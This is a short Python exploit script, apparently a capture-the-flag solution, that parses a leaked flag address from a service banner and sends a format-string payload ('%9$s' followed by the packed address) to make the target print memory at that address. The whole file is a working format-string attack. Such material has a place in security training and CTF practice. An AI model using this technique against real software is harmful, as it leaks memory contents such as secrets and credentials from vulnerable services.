import os
import re
import struct
import sys


banner = os.read(0, 256)
match = re.search(rb"flag @ (0x[0-9a-fA-F]+)", banner)
if match is None:
    raise SystemExit(f"unexpected banner: {banner!r}")

address = int(match.group(1), 16)
payload = b"%9$sAAAA" + struct.pack("<Q", address)[:6]
os.write(1, payload)
os.close(1)
response = os.read(0, 256)
sys.stderr.buffer.write(banner + response)
